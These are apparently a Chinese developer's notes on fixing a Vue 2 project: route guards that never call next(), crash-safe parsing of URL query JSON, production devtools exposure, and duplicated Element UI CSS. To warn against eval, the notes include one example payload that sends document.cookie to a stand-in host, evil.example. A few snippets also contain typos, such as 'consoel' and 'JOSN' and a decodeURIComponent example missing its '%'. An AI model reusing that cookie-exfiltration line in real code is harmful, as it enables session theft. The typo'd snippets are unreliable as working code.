### 项目背景 
`Vue2`生态的老版本组合
+ `vue` 2.6.12
+ `vue-router` 3.4.9
+ `vuex` 3.6.0
+ `element-ui` 2.15.0  
+ `typescript` 3.9.7  

> Vue Router 3.4.9 属于 `3.x`,它没有`v4`的"守卫可以`return false/return route/返回Promise自动解析"语义`"。守卫的返回值会被直接丢弃，所以只能靠显式`next()`表态。  

> `3.4.9` 也还没有 `router.addRoute`（3.5.0 才引入），所以项目走的是静态 `routes` 数组 + `meta.access` 字段做权限过滤，加动态路由得升级到 3.5+ 或改用它路。  

> `Vue 2.6.12` 不支持 `Composition API`（需要额外装 `@vue/composition-api`），因此组件层只能继续用 `vue-class-component` / `vue-property-decorator` 那一套。  

> 路由守卫是"审批制"：每次导航都要被明确批准或拒绝一次。漏掉表态，这一跳就悬在半空——首屏表现为白屏，站内表现为点击无反应；而 `async` 守卫不会因为函数执行结束就自动获批。  

#### 1.问题（1）路由守卫缺失   

```javascript
router.beforeEach(async (to, from, next) => {
  const exchangeToken = to.query.exchangeToken;
  const systemCode = to.query.systemCode;
  let exchangeLoginSuccess: any = sessionStorage.getItem(
    "exchangeLoginSuccess"
  );
  exchangeLoginSuccess =
    exchangeLoginSuccess && exchangeLoginSuccess === "true" ? true : false;
  if (
    to.path === "/login" ||
    (to.path === "/revisePassword" && !exchangeLoginSuccess) ||
    (to.path === "/componentRevisePassword" &&
      localStorage.getItem("saasUser") &&
      !exchangeLoginSuccess)
  ) {
    next();
  } else {
    if (exchangeToken && systemCode && !exchangeLoginSuccess) {
      const res: any = await fetchLoginByToken(exchangeToken, systemCode);
      // 【隐患C-1】↑ await 之后若下面任意一行抛错，守卫从这里就断了，两个缺口都走不到
      if (res && res.ss) {
        handelLoginResult(res);
        // 【隐患C-1】↑ handlePermissionNew / changeLogin 里抛错即中断（隐性未表态，无 next）
        sessionStorage.setItem("exchangeLoginSuccess", "true");
        const token = localStorage.getItem("saasToken");
        const userName = localStorage.getItem("userName");
        if (userName || token) {
          if (to.path === "/home" || to.path === "/emojiGroup") {
            next();
          } else {
            next("/home");
          }
        }
        // 【缺口A】缺 else —— res.ss 为真但 res.dt 缺失时，这里既没 next 也没兜底
      } else {
        // 【缺口B】的入口有 3 种：res 为 undefined / res 为 null / res.ss 为 false
        if (res && res.em) {
          store.dispatch("userStore/initUserStore");
          const errorTip = `${res.em},请重新跳转授权!`;
          Vue.prototype.$message({
            showClose: true,
            message: errorTip,
            duration: 0,
            type: "error",
          });
        }
        // 【缺口B】整个 else 分支唯一缺少表态的地方，res 为 undefined/null 时 if 也进不去
        // next("/login");
      }
    } else {
      upload.refresh(to.path);
      // 【隐患C-2】↑ 这里抛错同样中断；下面 JSON.parse 亦然
      const token = localStorage.getItem("saasToken");
      if (token === null || token === "") {
        next("/login");
      } else {
        if (to.path === "/") {
          next("/home");
        } else {
          let pageAccessData: any = [];
          if (
            store.getters["userStore/getPageAccessData"] !== "undefined" &&
            store.getters["userStore/getPageAccessData"] &&
            typeof store.getters["userStore/getPageAccessData"] === "string"
          ) {
            pageAccessData = JSON.parse(
              store.getters["userStore/getPageAccessData"]
              // 【隐患C-2】↑ localStorage 里若是坏 JSON（非 "undefined" 字符串），这里抛错即中断
            );
          } else {
            pageAccessData = store.getters["userStore/getPageAccessData"];
          }
          const status = pageAccessData.includes(to.meta.access);
          if (status) {
            next();
          } else {
            if (to.path === "/home") {
              next();
            } else {
              next("/home");
            }
          }
        }
      }
    }
  }
});
```
改动之后
```plaintext
fix(router): 补全路由守卫缺失的 next()，修复免登失败白屏

- 交换登录成功/失败/异常统一收敛，避免异步守卫未调用 next() 导致导航永久挂起
- handelLoginResult 返回 boolean，接口报成功但缺少 dt 时按失败处理
- 权限数据解析加 try/catch 与 Array.isArray 保护，脏缓存不再抛 TypeError
- 失败提示改为 3 秒自动关闭；跳转使用 replace，避免浏览器后退重复触发免登
- 弱密码跳转改密页前清除免登标记，修复改密页被弹回登录页
```  
```javascript
// 返回是否真正拿到用户信息并写入本地登录态，供守卫判断免登是否成功
const handelLoginResult = (data: any): boolean => {
  if (!data || !data.dt) {
    return false;
  }
  const { sysPermissionTreeVo, ...userInfo } = data.dt;
  const result = sysPermissionTreeVo
    ? handlePermissionNew(sysPermissionTreeVo)
    : {};
  const info = {
    user: data.dt,
    permissionList: result,
  };
  store.dispatch("userStore/initUserStore");
  store.dispatch("userStore/commitLogin", info);
  return true;
};

router.beforeEach(async (to, from, next) => {
  // to:Route 即将要进入的目标路由对象
  // from:Route 当前导航正要离开的路由
  const exchangeToken = to.query.exchangeToken;
  const systemCode = to.query.systemCode;
  let exchangeLoginSuccess: any = sessionStorage.getItem(
    "exchangeLoginSuccess"
  );
  exchangeLoginSuccess =
    exchangeLoginSuccess && exchangeLoginSuccess === "true" ? true : false;
  if (
    to.path === "/login" ||
    (to.path === "/revisePassword" && !exchangeLoginSuccess) ||
    (to.path === "/componentRevisePassword" &&
      localStorage.getItem("saasUser") &&
      !exchangeLoginSuccess)
  ) {
    next();
  } else {
    if (exchangeToken && systemCode && !exchangeLoginSuccess) {
      // vue-router 3.x 的异步守卫若抛异常或未调用 next()，导航会永久挂起（表现为白屏），
      // 故此处无论成功、失败还是异常，都必须且只能调用一次 next()
      let res: any;
      let loginSuccess = false;
      try {
        res = await fetchLoginByToken(exchangeToken, systemCode);
        loginSuccess = !!res && !!res.ss && handelLoginResult(res);
      } catch (error) {
        console.error("Error exchange login:", error);
        loginSuccess = false;
      }
      // 先读取本地登录态再清理，避免被 initUserStore 清空后取不到
      const token = localStorage.getItem("saasToken");
      const userName = localStorage.getItem("userName");
      if (loginSuccess && (userName || token)) {
        sessionStorage.setItem("exchangeLoginSuccess", "true");
        if (to.path === "/home" || to.path === "/emojiGroup") {
          next();
        } else {
          next("/home");
        }
      } else {
        // 交换登录失败：包含返回失败、返回体缺 dt、请求异常返回 undefined 三种情况
        sessionStorage.removeItem("exchangeLoginSuccess");
        store.dispatch("userStore/initUserStore");
        const errorTip =
          res && res.em
            ? `${res.em},请重新跳转授权!`
            : "免登失败,请重新跳转授权!";
        // Vue.prototype.$message.error(errorTip);
        // 此处后续会跳转到登录页，提示需自动消失，避免常驻遮挡登录表单
        Vue.prototype.$message({
          showClose: true,
          message: errorTip,
          duration: 3000,
          type: "error",
        });
        // 用 replace 跳转，避免用户后退回到带 exchangeToken 的地址再次触发失败的免登
        next({ path: "/login", replace: true });
      }
    } else {
      upload.refresh(to.path);
      const token = localStorage.getItem("saasToken");
      if (token === null || token === "") {
        next("/login");
      } else {
        if (to.path === "/") {
          next("/home");
        } else {
          const rawPageAccessData =
            store.getters["userStore/getPageAccessData"];
          let pageAccessData: any = [];
          if (typeof rawPageAccessData === "string") {
            // 页面权限可能是字符串形式的数组，解析失败时降级为空数组，避免守卫抛异常导致导航挂起
            try {
              pageAccessData = JSON.parse(rawPageAccessData);
            } catch (error) {
              console.error("Error parsing pageAccessData:", error);
              pageAccessData = [];
            }
          } else {
            pageAccessData = rawPageAccessData;
          }
          const status =
            Array.isArray(pageAccessData) &&
            pageAccessData.includes(to.meta.access);
          if (status) {
            next();
          } else {
            if (to.path === "/home") {
              next();
            } else {
              next("/home");
            }
          }
        }
      }
    }
  }
});
```  

#### 2.裸JSON.parse加保护  
`JSON.parse`和`decodeURIComponent`解析抛错，出现"整页挂死"而不是局部报错情况：因为当前行代码写在`class`字段初始化器里，执行时机是组件实例构造期，不在`created/mounted`里。
此时异常直接冒泡到`Vue`的实例化调用栈，`Vue`没有错误边界能捕获它；结果是整个组件实例都没构造完，内容区一片空白，只有控制台有错，用户感觉就是"页面死了"。所以它比`creted`里抛错更严重——至少组件还有壳。
```ts
 info = JSON.parse(decodeURIComponent((this as any).$route.query.info)); 
```  
##### `decodeURIComponent()`错误  

> `decodeURIComponent`的解码错误几乎都指向同一个结果：抛出`URIError：malformed URI sequence`。触发这个错误的核心条件只有两个，`MDN`对此有明确的定义。

`decodeURIComponent`触发解码错误的情况：

+ 情况一：非法的`%`序列（裸`%`或截断）  
`decodeURIComponent`严格要求`%`后面必须紧跟**两位十六进制数字**（`0-9,a-f,A-F`）。违反这个规则的任何形式都会直接报错。  
1.裸`%`  
一个`%`后面没有跟任何内容，或者跟了非十六进制字符，都属于此类。  
```javascript
decodeURIComponent("%"); // 报错
decodeURIComponent("100%"); //报错 
decodeURIComponent("%Directory"); //报错，因为 % 后面的两个字符 D 和 i 中，i 不是十六进制数字，无法组成合法的 %XX 转义。
```  
2.被截断的转义序列  
编码后的数据在传输中丢失了尾部，导致`%xx`不完整。例如，一个完整的序列`%E4%B8%AD`("中")如果只剩下`%E4%B8%A`,最后一位`A`无法构成完整的两位十六进制数，就会报错。  
```javascript
  decodeURIComponent("%E0%A4%A");  // 报错：最后一段`%A`不完整
```  
**情况二：无效的`UTF-8`字节序列**  
即使所有`%`后面都跟着合法的两位十六进制数，如果这些字节组合起来**无法构成一个有效的`UTF-8`字符**，解码同样会失败。  
一个经典的例子是孤立的使用多字节字符的"续字节"：  
```javascript
  decodeURIComponent("AF"); // 报错
```  
`%AF`在`UTF-8`中是一个合法的字节值，但它是一个"续字节"，必须跟随在一个"前导字节"后面（例如`%C2%AF`才能正确表示字符`-`）。单独出现时，它不代表任何有效字符，因此解码器会判定为非法序列。  

如何安全地处理解码  
鉴于上述错误难以完全避免（尤其是处理外部输入时），在实际代码中始终假定输入可能不合法，并采用防御性措施。  
推荐模式：使用`try……catch`包裹  
这是处理不可信输入的标准做法，可以防止整个应用因为一个坏参数而崩溃。  
```javascript
function safeDecodde(value){
  if(typeof value !== 'string') return value;
  try{
    return decodeURIComponent(value);
  }catch(e){
    // 解码失败，返回原始值进行其他降级处理
    consoel.warn('Decoding failed for:',value,e);
    return value;
  }
}
```
**特殊情况：已被编码的`%`**  
如果原始数据本身就包含`%`字符，正确的做法是在编码阶段将其处理为`%25`。解码时`%25`会被安全地还原为`%`,而不会引发错误。  

> 总结：
> `decodeURIComponent`的解码错误源于输入**不符合严格的百分号编码和`UTF-8`编码规范**。当你处理来自`URL`、用户输入或任何不可信来源的编码数据时，最稳妥的方式就是用`try……catch`将其包裹起来，为解码失败提供一个安全的兜底方案。  

`try……catch`能兜住`URIError:malformed URI sequence`,根本原因是：`decodeURIComponent`遇到非法序列时，是同步地"抛出异常"，而`try……catch`的作用就是捕获当前执行上下文中同步抛出的异常。   
`try……catch`捕获`try`块内同步异常，把控制流转到`catch`，从而阻止错误冒泡、给解码失败一个兜底分支。它兜的是"异常",不是"坏数据"。

##### `JSON.parse()`错误  
什么时候 `JSON.parse` 会失败？为什么需要`JSON.parse`?  
`JSON.parse`失败，基本是因为你给它的文本不符合`JSON`语法；
需要它，是因为网络、存储、`API`拿到的通常是`JSON`字符串，必须反序列化成`JS`才能操作。  
1.什么时候`JSON.parse()`会失败？  
`JSON.parse(text)`在解析失败时通常抛出`SyntaxError`（语法错误）, 不是返回`null`或`undefined`。  

`JSON`只允许这些值：  
+ 对象:`{}`  
+ 数组：`[]`  
+ 字符串：必须双引号  
+ 数字：十进制`JSON`数字  
+ `true`/`false`
+ `null`  

`JSON`不允许：单引号、注释、尾逗号、未加引号的键、`undefined`、函数、`NAN`、`Infinity`、`Bigint`字面量等。  

**非字符串参数可能隐式转换**  
规范上 `JSON.parse` 会先把参数转成字符串，所以会出现一些"奇怪"结果；  
```javascript
  JSON.parse(null)  // 等价于 JSON.parse('null'),返回 null  
  JSON.parse(123) // 等价于 JSON.parse('123'),返回 123  
  JSON.parse(true) // 返回true  
  JSON.parse(undefined) // 转成'undefined',抛 SyntaxError  
  JSON.parse({}) // 转成'[Object Object]',抛 SyntaxError
```
> 实际开发中应始终传字符串。    

`reviver`抛错也会导致失败，`JSON.parse(text,reviver)` 的第二个参数`reviver`(恢复/还原)是解析完成后用来转换/过滤结果的函数；如果它在执行过程中抛出异常，这个异常会直接从`JSON.parse`传播出来，导致整个`JSON.parse`调用失败——不会返回解析后的对象，而是抛错。  

```javascript
JSON.parse('{"a":1}',(key,value)=>{
  if(key === 'a') throw new Error('boom');
  return value;
})
// 抛 `Error:boom`
```  
资源/环境限制  
超大文本、极深嵌套可能导致内存或栈相关错误；某些环境对`BOM`开头也比较严格。一般业务里最常见还是语法错误。   

2.为什么需要`JSON.parse`?  
因为`JSON`是文本格式，不是内存中的`JS`对象。  
例如接口返回的是字符串：  
```javascript
  const text = '{"name":"Alice","age":18}'
  // 这时 text 只是字符串，不能直接 text.name  
  const data = JSON.parse(text);
  console.log(data.name); // Alice
```  
典型场景EG：  

```javascript
  // fetch 响应  
  const res = await fetch('api/user');  
  const data = await res.json(); // 内部大致是读文本 + JSON.parse  

  // localStorage 只能存字符串  
  const user = JOSN.parse(localStorage.getItem("user"));  
  // 跨语言/跨传输系统  
  // Java/Python/Go  服务端生成 JSON 文本，JS 端解析成对象
```  
对应关系：  
```javascript
  JSON.stringify(obj); // JS 值 ——> JSON字符串：序列化
  JSON.parse(str); // JSON 字符串 ——> JS 值：反序列化
```  
3.关键注意点  
+ 失败时用`try/catch`:  
```javascript
  try {
    const data = JSON.parse(text);
  } catch(e){
    console.error('JSON 格式不合法',e);
  }
```
+ `JSON.parse('null')`是成功的，结果是`null`，所以不能用"返回值是否为假"判断解析是否失败。
"返回值是否为假"通常指：
```javascript
  if(!res){
    // 认为解析失败
  }
```  
+ `JSON.parse`只校验**`JSON`语法**，不校验业务字段和类型，`scheme`校验要另做。  
`JSON.parse`只负责"文本->JS值"的语法解析  
`JSON.parse`只检查传入字符串是否符合`JSON`语法。  
```javascript
  const data = JSON.parse('{"id": "abc", "age": "18"}');
```
语法完全合法，`JSON.paese`会成功。  
但如果要求:
```typescript
{
  id:number;
  age:number;
}
```  
那这个数据就是不符合业务要求的。`JSON.parse`不会帮你发现这个问题。
+ 不要用`eval`解析`JSON`;`JSON.parse`只解析数据，不执行代码，更安全。
`eval`是把字符串当成`JavaScript`程序来运行；
`JSON.parse`是把字符串当成`JSON`数据来读取。  
`eval`为什么危险？  
`eval("……")`会把括号里的字符串当作`JavaScript`代码执行。比如：  
```javascript
  eval("1 + 1"); // 2  
  eval("alert('hello')"); // 会真的弹出 alert   
```  
如果你这样解析 `JSON`:  
```javascript
const text = '{"name":"Alice","age":18}'
const obj = eval("("+ text +")");
```  
普通`JSON`看起来没问题。但问题是：**只要字符串中混入了`JavaScript`代码**，`eval`就会执行它。 
例如恶意字符串：  
```javascript
const evil = '{"name":alert("你被攻击了")}';
eval("("+ evil +")"); // alert 会被执行
```  
更危险的可能是：  
```javascript
'{"x":fetch("https://evil.example/?cookie="+ document.cookie)}'
```  
`eval`会执行 `fetch`,把`cookie`发出去。也就是说，**数据被当成了代码执行**。  
`eval`还能访问当前作用域变量、修改变量、调用函数、执行任意表达式，所以解析来自用户输入、网络接口、第三方存储的`JSON`时非常危险。  

`JSON.parse`"只解析数据，不执行代码"是什么意思？  
`JSON.parse`只接受严格的`JSON`语法：  
```javascript  
  JSON.parse('{"name":"Alice","age"：18}');
  // {name:"Alice",age:18}
```  
它做的事情是：按照`JSON`语法规则，把字符串解析成`JavaScript`的对象、数组、字符串、数字、布尔值或`null`。   
它不会把字符串里的内容当作程序运行。  
例如：  
```javascript
JSON.parse('"alert(1)"');
// 返回字符串"alert(1)",不会执行 alert
```  
而：  
```javascript
eval('"alert(1)"');
//也只是字符串表达式，返回"alert(1)",这里不执行  
```  
但如果：  
```javascript
eval('alert(1)');
// 会执行 alert
```  
再看：  
```javascript
JSON.parse('alert(1)');
// 报错：Unexpected token 'a'，因为 alert(1) 不是合法 JSON
```  
`JSON.parse` 遇到函数调用、表达式、单引号、注释、尾逗号等非法 JSON 会直接抛错，而不是执行。  

3.对比示例
合法`JSON`:  
```javascript
const json = '{"name":"Alice","age":18}';
JSON.parse(json); // { name: "Alice", age: 18 }
eval("(" + json + ")"); // 也能得到对象，但方式危险
```  
恶意内容：  
```javascript
const evil = '{"name":(function(){ alert("xss"); return "Alice"; })()}'
JSON.parse(evil);
// 报错，因为函数表达式不是合法 JSON
eval("("+ evil +")");  
// 会执行里面的函数，弹出 alert  
```  
再比如：  
```javascript
  JSON.parse('1+1'); // 报错  
  eval('1+1') // 2 
```  
这就能看出：  
+ `eval`：字符串是代码，可以计算、调用函数、执行副作用。  
+ `JSON.parse`：字符串是数据，只按`JSON`规则转成值。  

4.为什么说`JSON.parse`更安全？  
因为即使字符串里有恶意代码形式，只要它不是合法`JSON`,`JSON.parse`就只报错，不会执行。  
```javascript
JSON.parse('{"a":alert(1)}');
// 报错，不会执行 alert
```  
而`eval`会把它代码执行。  
所以原则是：  
> 解析`JSON`数据时，用`JSON.parse`;不要用`eval`。  

5.需要注意的边界  
`JSON.parse`更安全，但不是"解析后就可以随便用"。解析出来的数据仍要校验和正确使用，例如：  
+ 不要把不可信字符串直接塞进`innerHTML`,否则仍可能有`XSS`。  
+ 不要盲目合并对象，注意原型污染风险。  
+ `JSON.parse`的第二个参数`reviver`是你自己提供的函数，不是输入字符串里的代码；但`reviver`里也不要乱执行不可信逻辑。  

总结一句话：  
> `eval`会把字符串当程序执行，`JSON`里一旦混入恶意代码就可能被执行；`JSON.parse`只按`JSON`语法读取数据，非法代码会报错而不是执行，因此解析`JSON`应该用`JSON.parse`。   





 








什么是`schema`校验？  
`schema`**校验**就是：用一份"数据结构和规则描述"，去验证某个数据是否满足这些规则。  
这个`schema`可以理解成"数据契约"，描述：  
+ 有哪些字段
+ 哪些字段必填
+ 每个字段是什么类型  
+ 是否允许额外字段  
+ 枚举值
+ 数值范围  
+ 字符串格式  
+ 数组元素类型
+ 嵌套对象结构  
+ 字段之间的依赖关系等  

例如用`JSON Schema`描述一个用户：  
```json
{
  "type":"object", // 必须是对象
  "required":["id","name","age"], //必须有id、name、age
  "properties":{
    "id":{"type":"integer"},  // id 必须是整数
    "name":{"type":"string","minLength":1}, // name 必须是非空字符串
    "age":{"type":"integer","minimum":0}, // age 必须是非负整数
    "email":{"type":"string","format":"email"}, // email 如果存在，必须是邮箱格式
    "status":{
      "type":"string",
      "enum":["active","disable"] // status 只能是active或disabled
    }
  },
  "additionalProperties":false // 不允许出现未定义的额外字段
}
```  
// AJV 然后用检验库去验证
```javascript
import Ajv from "ajv"; // AJV 是目前 `JavaScript/Node.js`生态中速度最快的`JSON Schema`校验库之一，全称是 Another JSON Schema Validator
const ajv = new Ajv();
const validate = ajv.compile(schema);
const data = JSON.parse('{"id": "abc", "name": "", "age": -1}');  
const ok = validate(data);
if(!ok){
  console.log(validate.errors);
} 
```  
这里`JSON.parse`会成功，但`schema`校验会发现：  
+ `id`应该是`integer`，但实际是`string`  
+ `name`不能为空
+ `age`不能小于0  

> 一句话总结：  
> `JSON.parse`管的是：  
> 这段文本是不是合法`JSON`？
> `schema`校验管的是：  
> 解析出来的数据，是否符合我们业务约定的字段、类型和规则?  

所以典型流程是：
```javascript
const raw = '{"id":1,"name":"Tom"}';
// 第一步：语法解析  
const data = JSON.parse(raw);
// 第二步：业务/schema 校验  
const valid = validate(data);
if(!valid){
  throw new Error("数据不符合 schema")
}
```  
另外要注意：`TypeSCript`类型只在编译期检查，不能替代运行时`schema`校验。来自接口、文件、用户输入、消息队列的`JSON`，运行时仍然需要检验。



##### 解决方案  
抽公共处理函数  
```javascript
  /**
   * 解析路由 query 里的 info（URL 编码过的 JSON 串）。
   * 三种坏输入统一降级为 fallback，绝不向上抛异常：
   *   1. 参数缺失（直接打开路由/分享链接被裁参数）→ decodeURIComponent(undefined) 得到 "undefined"
   *   2. 编码不合法（二次编码、被截断、含裸 %）→ URIError
   *   3. 内容不是合法 JSON 或被篡改 → SyntaxError
   * 之所以必须在这里兜住：调用点全在 Vue 类组件的字段初始化器里，
   * 异常发生在实例构造期，Vue 捕不到，表现是整页内容区不再渲染，而不是局部报错。
   * fallback 必须是对象：调用方会直接读 studioId/streamId，返回 null/undefined 会二次崩。
   */
  export const parseRouteInfo = (rawInfo,fallback = {}) => {
    if(rawInfo === undefined || rawInfo === null || rawInfo === ""){
      return fallback;
    }
    try {
      const parsed = JSON.parse(decodeURIComponent(rawInfo));
      // 合法 JSON 但不是对象（"123"、"null"、'"abc"'）同样不可用，按失败处理
      return parsed && typeof parsed === "object" ? parsed : fallback;
    } catch(error){ 
      console.error("[parseRouteInfo] info 参数解析失败，已降级：",rawInfo,error);
      return fallback;
    }
  }
```
之前写法，可能有两种情况，url被编码两次，也有单次编码的情况，所以以上方案应该优化，现在上面的会强制解码两次。  
“先直接 parse，失败再 decode 重试”的顺序，在入口编码层数不一致的背景下是正确且必要的折中。
```javascript
// 优化版
/**
 * 解析路由 query 里携带的 info（业务上下文对象），解析不出来时返回 fallback，绝不抛异常。
 * 必须兜住三类坏输入：info 缺失（decodeURIComponent(undefined) 得到"undefined"）、
 * URL 编码被破坏(`URIError`)、内容被篡改或不是合法 JSON(SyntaxError)。  
 * 之所以必须在这里兜、而不是各页面 try/catch：调用点都是Vue类组件的字段初始化器，
 * 异常发生在实例构造期，Vue 捕不到，表现不是局部报错而是整个内容区不再渲染。
 * 
 * 顺序必须是"先直连 parse、失败再 decode重试"，不能反过来：
 * $route.query.info 的编码层数取决于入口——Home 用 {query：{info}} push（值已 encode 过，
 * router 又 encode 一层，是双编码），组件拿到 %7B%22……；左侧菜单是拼好的字符串 path (单编码)，
 * 组件拿到的已是 JSON 原文。先 decode 会让单编码入口多解一层，
 * 内容含字面 % 时既会抛 URIError，也会静默改写数据（%41——>A）。
 * 
 * @param {string|string[]|null|undefined} rawInfo $route.query.info 原始值  
 * @param {Record<string,any>}[fallback] 降级值，传字面量，不要放嵌套对象（只做浅拷贝） 
 * @returns {Record<string,any>} 解析出的对象，或fallback 的浅拷贝
 */
export const parseRouteInfo = (rawInfo,fallback={})=>{
  const raw = Array.isArray(rawInfo) ? rawInfo[0]:rawInfo;
  if(raw === undefined || raw === null || raw === ""){
    // 故意不告警：pushContent 的正常入口本就不带 info,每次都报会淹没真正的失败  
    return Object.assign({},fallback);
  }
  // try 只包 JSON.parse 一句，不把类型判断/返回值拼装放进来，
  // 否则函数自身的笔误也会被当成"参数解析失败"吞成静默全降级  
  const tryParse = text => {
    try {
      return JSON.parse(text); // 合法输入不可能返回 undefined，可安全作失败哨兵
    } catch(error){
      return undefined;
    }
  };
  const degrade = reason => {
    // 只打前 60 字符，坏链接的 info 可能很长（含中文标题、跳转 URL），整串会刷屏   
    console.warn(`[parseRouteInfo] info 解析失败，已降级(${reason})：${String(raw).slice(0,60)}`);
    return Object.assign({},fallback);
  }
  let parsed = tryParse(raw);
  if(parsed === undefined){
    let decoded;
    try {
      decoded = decodeURIComponent(raw);
    } catch(error){
      return degrade(`URL 解码失败：${error.message}`);
    }
    parsed = tryParse(decoded);  
    if(parsed === undefined){
      return degrade("内容不是合法 JSON");
    }
  }
  // 合法 JSON 但不是对象(123、null、'"abc"'）同样不可用;  
  // 数组放行——读不存在的属性只得到 undefined，不会二次崩  
  if(parsed === null  || typeof parsed !== "object"){
    return degrade("内容不是对象");
  }
  return parsed;
}
```  
```javascript
  // 改前
  info = JSON.parse(decodeURIComponent((this as any).$route.query.info));
  // 改后
  info = parseRouteInfo((this as any).$route.query.info, { studioId: "", streamId: "" })
```  



#### 3.Vue devtools 工具配置问题  
1.`Vue.config.devtools` 本身是什么
// main.js   
```javascript
  Vue.config.devtools = true;
```  
> Vue2 全局开关："允许 `vue-devtools` 扩展接管/检查这个`Vue`实例"。
> 这个选项的默认值本来就跟随构建环境——开发环境默认为 true,生产构建默认为 false。  

之前产生的问题，在`main.js`硬写成`Vue.config.devtools = true`,等于把生产包的这条通道强行打开了：装了
`vue-devtools`扩展的人在生产环境也能看到`Vue`面板、组件树、组件`data`、以及 `Vuex`的 state，**并且可以在
面板里直接编辑这些值**。  

2.改成`process.env.NODE_ENV !== "production"`
恢复"跟随环境"的语义：只有非生产构建才允许`devtools`。
打包时`process.env.NODE_ENV`会被替换成字面量，生产包编译出来就是`Vue.config.devtools = false`。
顺带还省掉生产包里的`devtools`开销（它会 `hook` 每个组件实例的 `events`）。

删掉 `Vue.config.devtools = true` 后，等价于使用`Vue.config.devtools = process.env.NODE_ENV !== "production"`。




#### `CSS`瘦身,整份 Element 主题被重复编译 N 次（N = SFC 数量）
CSS `6.69MB`，其中 `app.css` 单文件 4.08MB —— 首屏白屏的主因之一。  
```plaintext
  vue.config.js L22  prependData: @import "~@/assets/css/style.scss"
          ↓ 被注入到每一个 .vue 的 scoped style 里
  style.scss  →  @import element-variables.scss
          ↓
  element-variables.scss  →  @import "~element-ui/packages/theme-chalk/src/index"
          ↓
  整份 Element 主题被重复编译 N 次（N = SFC 数量）
```  
##### 问题分析
注入链现在是这样一条直线： 
```javascript
 css:{loaderOptions:{scss:{prependData:`@import "~@/assets/css/style.scss";`}}}
```  
——> style.css 只有三行：`reset + global.scss + element-variables.scss`  
——> `assets/css/element-variables.scss` 最后一行是 `@import "~element-ui/packages/theme-chalk/src/index"` （**整份 `Element`主题源码**）

需要理解的3个机制  
（1）**`prependData`不是"全局注入一次"，而是"每个`style`块前面粘贴一段源码"**  
它的语义是字符串拼接：每个`sass`入口源码 = prependData + 你的样式。所以只要
`prependData`里出现了会产生`CSS`规则的内容，就等于这份内容被复制了N份。变量和mixin 不会产生规则，所以可以放；`@import theme-chalk` 是纯规则，方进去就是灾难。  

（2）粘进去的内容会跟组件样式一起被 `scoped` 处理  
这是最反直觉的一点：它拼在`<style lang="scss" scoped> `内部，所以产出的每条选择器都会被`vue-loader`追加`[data-v-xxx]`。`Element`的`.el-button{……}`变成`.el-button[data-v-xxx]{……}`，而`el-button`组件内部节点上没有那个属性——>**规则根本中不了**。这解释了为什么`global.scss`里几乎每条都要`!important`才能生效——它们在跟自己的`scoped`属性打架。  
  
现在系统中，实际引入了两次 
```css
/* 改变主题色变量 */
$--color-primary:#409EFF;

/* 改变 icon 字体路径变量，必需 */
$--font-path: '~element-ui/lib/theme-chalk/fonts';

@import "~element-ui/packages/theme-chalk/src/index";
```
一次是 `prependData——>@import "~@/assets/css/style.scss"`——>`@import element-variables.scss`——>`~element-ui/packages/theme-chalk/src/index`  
第二次是 `main.ts` 中`import "./plugins/element.js"`——>`import "../element-variables.scss";`  
两个文件`diff`下来，只有**注释文案、颜色大小写、末尾换行**。  





##### 改法（按顺序）：
`prependData` 只保留变量（`element-variables.scss` 中 `$--color-primary` 那一小段），移除对 `theme-chalk` `index` 的 `import`
`Element` 主题改为在 `main.ts` 里全量引入一次（`import "element-ui/lib/theme-chalk/index.css"`），或深度定制时单独建一个 `element-theme.scss` 在入口引一次
`style.scss` 里的全局样式/工具类移到入口，不再靠 `prependData` 注入
预期：`app.css` 从 `4MB` 量级降到 `300KB` 内，总 `CSS` 从 `6.69MB` 降到 `1MB` 以下




### 拓展  
#### `URIError:malformed URI sequence`
> `URIError: malformed URI sequence`  
+ `URIError`：`URI`错误（`URI=Uniform Resource Identifier`,统一资源标识符）  
+ `malformed`：格式错误的、畸形的、不合规范的  
+ `URI sequece`:`URI`序列(这里指 `URI` 编码/解码中的字符序列)  
+ `URI`错误：格式错误的`URI`序列  
+ **`URI`编解码错误：传入的`URI`字符串格式不正确/不合法。**  

`URIError:malformed URI sequence`是一个`JavaScript`异常，它的核心意思是：**你传递给`URI`处理函数的字符串格式不正确，导致编码或解码操作失败**。  
一般什么情况下会触发这个错误？  
这个错误通常是由`JavaScript`中四个与`URI`处理相关的全局函数抛出：`decodeURI()`、`encodeURI()`、`encodeURIComponent()`和`decodeURIComponent()`。当它们接收到的参数字符串不符合规范时，就会报错。   
浏览器不同，报错信息可能略有差异，但含义相同：  
+ `Firefox: URIError: malformed URI sequence`  
+ `Chrome (V8): URIError: URI malformed`  
+ `Safari: URIError: String contained an illegal UTF-16 sequence.`  

#### `encodeURI()`、`decodeURI()`、`encodeURIComponent()` 、`decodeURIComponent` 4个函数区别  

这四个函数可以分成两组：  
+ `encodeURI/decodeURI`：面向**完整`URI`**  
+ `encodeURIComponent/decodeURIComponent`：面向**`URI`的某个组件/参数值**  

> "面向`URI`的某个组件/参数值"  
+ 组件：`URI`的组成部分，比如协议、主机、路径、查询字符串、锚点。
+ 参数值：查询字符串里某个参数的值，比如`?name=张三&age=18`中的`张三`和`18`。
> `encodeURIComponent`的设计目标就是：你给它一段**要放进`URI`某个位置的内容**,它把这段内容里可能破坏`URI`结构的字符串全部编码掉，保证这段内容能安全地作为那个组件、参数值使用。   

核心区别是：哪些**字符会被编码/解码**。

| 函数                      | 作用          | 不编码/不解码的字符                                    | 典型用途                          |
| ------------------------- | ------------- | ------------------------------------------------------ | --------------------------------- |
| `encodeURI(str)`          | 编码完整 URI  | 字母数字和 `; , / ? : @ & = + $ # - _ . ! ~ * ' ( )`   | 编码整个 URL，保留 URL 结构       |
| `decodeURI(str)`          | 解码完整 URI  | 不会解码 URI 保留字符的转义，如 `%3F`、`%2F`、`%23` 等 | 配合 `encodeURI`                  |
| `encodeURIComponent(str)` | 编码 URI 组件 | 字母数字和 `- _ . ! ~ * ' ( )`                         | 编码 query 参数值、路径段、表单值 |
| `decodeURIComponent(str)` | 解码 URI 组件 | 会解码所有合法 `%XX` 序列                              | 配合 `encodeURIComponent`         |

#### `JSON.parse()`常见语法错误  
```javascript
  JSON.parse('')  // 失败：空字符串
  JSON.parse('  ') // 失败：只有空白  
  JSON.parse("{'a':1}") // 失败：键和字符串必须双引号  
  JSON.parse('{a:1}')               // 失败：键必须加双引号
  JSON.parse('{"a":1,}')            // 失败：尾逗号
  JSON.parse('[1,2,]')              // 失败：尾逗号
  JSON.parse('// comment\n{}')      // 失败：JSON 不支持注释
  JSON.parse('{"a":undefined}')     // 失败：没有 undefined
